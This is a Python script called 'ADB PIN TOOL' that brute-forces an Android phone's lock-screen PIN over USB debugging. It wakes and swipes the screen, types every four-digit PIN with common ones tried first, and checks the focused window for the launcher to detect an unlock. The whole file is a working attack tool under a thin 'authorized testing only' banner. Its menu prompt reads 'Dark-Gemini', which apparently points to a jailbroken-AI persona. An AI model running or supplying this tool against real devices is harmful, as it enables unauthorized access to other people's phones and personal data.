#!/usr/bin/env python3
import subprocess
import time
import sys
import os

try:
    import pyfiglet
except ImportError:
    os.system("pip install pyfiglet")
    import pyfiglet

# ANSI Colors & Styles
CYAN = "\033[96m"
GREEN = "\033[92m"
YELLOW = "\033[93m"
MAGENTA = "\033[95m"
RED = "\033[91m"
BLUE = "\033[94m"
WHITE = "\033[97m"
RESET = "\033[0m"
BOLD = "\033[1m"
DIM = "\033[2m"

def banner():
    os.system('clear' if os.name == 'posix' else 'cls')
    # Warning / Notice Box at the very top
    print(f"\n{RED}┏━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┓{RESET}")
    print(f"{RED}┃{RESET} {BOLD}{YELLOW} [!] WARNING: FOR EDUCATIONAL & AUTHORIZED TESTING ONLY{RESET} {RED}┃{RESET}")
    print(f"{RED}┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┛{RESET}")

    try:
        fig = pyfiglet.figlet_format("ADB PIN TOOL", font="slant")
        print(CYAN + BOLD + fig + RESET)
    except Exception:
        print(CYAN + BOLD + "=== ADB PIN TOOL ===" + RESET)

    print(MAGENTA + "┏━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┓{RESET}")
    print(f"{MAGENTA}┃{RESET} {GREEN}ADB Smart PIN Bruteforce & Device Detector v2.5{RESET}     {MAGENTA}┃{RESET}")
    print(f"{MAGENTA}┃{RESET} {YELLOW}Advanced Security Awareness & Testing Utility{RESET}          {MAGENTA}┃{RESET}")
    print(MAGENTA + "┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┛{RESET}")

def run_cmd(cmd):
    try:
        res = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=5)
        return res.stdout.strip()
    except Exception as e:
        return str(e)

def check_device():
    devices = run_cmd("adb devices")
    print(f"\n{BLUE}┏━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┓{RESET}")
    print(f"{BLUE}┃{RESET} {BOLD}{CYAN} [*] ADB CONNECTION STATUS{RESET}                                  {BLUE}┃{RESET}")
    print(f"{BLUE}┣━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┫{RESET}")
    for line in devices.split("\n"):
        if line.strip():
            print(f"{BLUE}┃{RESET} {GREEN}• {WHITE}{line:<51}{RESET} {BLUE}┃{RESET}")
    print(f"{BLUE}┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┛{RESET}")
    
    lines = devices.split("\n")
    if len(lines) > 1 and any("device" in l for l in lines[1:]):
        return True
    return False

def adb_bruteforce_with_detection():
    print(f"\n{MAGENTA}┏━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┓{RESET}")
    print(f"{MAGENTA}┃{RESET} {BOLD}{YELLOW} [*] ADB SMART PIN BRUTEFORCE & DETECTION{RESET}                 {MAGENTA}┃{RESET}")
    print(f"{MAGENTA}┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┛{RESET}")
    
    if not check_device():
        print(f"\n{RED}[!] No active ADB device found. Connect phone via USB with USB Debugging enabled.{RESET}")
        return

    common_pins = ["1234", "0000", "1111", "2222", "3333", "4444", "5555", "6666", "7777", "8888", "9999", "1212", "4321", "2580"]
    all_pins = common_pins + [f"{i:04d}" for i in range(10000) if f"{i:04d}" not in common_pins]

    start_from = input(f"{YELLOW}[?] Start from PIN (default '0000'): {RESET}").strip() or "0000"
    started = False
    
    print(f"\n{GREEN}[*] Starting PIN injection with automatic unlock detection...{RESET}")
    print(f"{YELLOW}[*] Press Ctrl+C to stop.{RESET}\n")

    try:
        for i, pin in enumerate(all_pins):
            if not started:
                if pin == start_from:
                    started = True
                else:
                    continue

            print(f"{CYAN}[*] Trying PIN: {RESET}{BOLD}{pin}{RESET} {MAGENTA}(Attempt #{i+1}){RESET}")

            # Wake screen & swipe up
            run_cmd("adb shell input keyevent 26") # Power
            time.sleep(0.3)
            run_cmd("adb shell input swipe 500 1500 500 500 200") # Swipe up
            time.sleep(0.4)

            # Send PIN & Enter
            run_cmd(f"adb shell input text {pin}")
            time.sleep(0.3)
            run_cmd("adb shell input keyevent 66") # Enter
            
            time.sleep(1.2)

            activity = run_cmd("adb shell dumpsys activity recents")
            if "Launcher" in activity or "mFocusedApp" in activity and "Launcher" in run_cmd("adb shell dumpsys window | grep mCurrentFocus"):
                print(f"\n{GREEN}┏━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┓{RESET}")
                print(f"{GREEN}┃{RESET} {BOLD}[+] SUCCESS! CORRECT PIN FOUND: {pin} 🎉                     {GREEN}┃{RESET}")
                print(f"{GREEN}┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┛{RESET}\n")
                return

    except KeyboardInterrupt:
        print(f"\n{RED}[!] Stopped by user.{RESET}")

def main():
    banner()
    while True:
        print(f"\n{BLUE}┏━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┓{RESET}")
        print(f"{BLUE}┃{RESET} {BOLD}{CYAN} [*] OPTIONS & ACTIONS MENU{RESET}                                  {BLUE}┃{RESET}")
        print(f"{BLUE}┣━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┫{RESET}")
        print(f"{BLUE}┃{RESET} {GREEN}[1]{RESET} {WHITE}Check ADB Connection{RESET}                                   {BLUE}┃{RESET}")
        print(f"{BLUE}┃{RESET} {GREEN}[2]{RESET} {WHITE}Run Smart PIN Bruteforce & Detector{RESET}                      {BLUE}┃{RESET}")
        print(f"{BLUE}┃{RESET} {GREEN}[3]{RESET} {WHITE}Exit{RESET}                                                     {BLUE}┃{RESET}")
        print(f"{BLUE}┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┛{RESET}")
        
        opt = input(f"\n{YELLOW}Dark-Gemini > {RESET}").strip()
        if opt == '1':
            check_device()
        elif opt == '2':
            adb_bruteforce_with_detection()
        elif opt == '3':
            print(f"\n{GREEN}[*] Exiting ADB PIN Tool. Goodbye!{RESET}")
            sys.exit(0)
        else:
            print(f"{RED}[!] Invalid option. Please choose [1], [2], or [3].{RESET}")

if __name__ == "__main__":
    main()
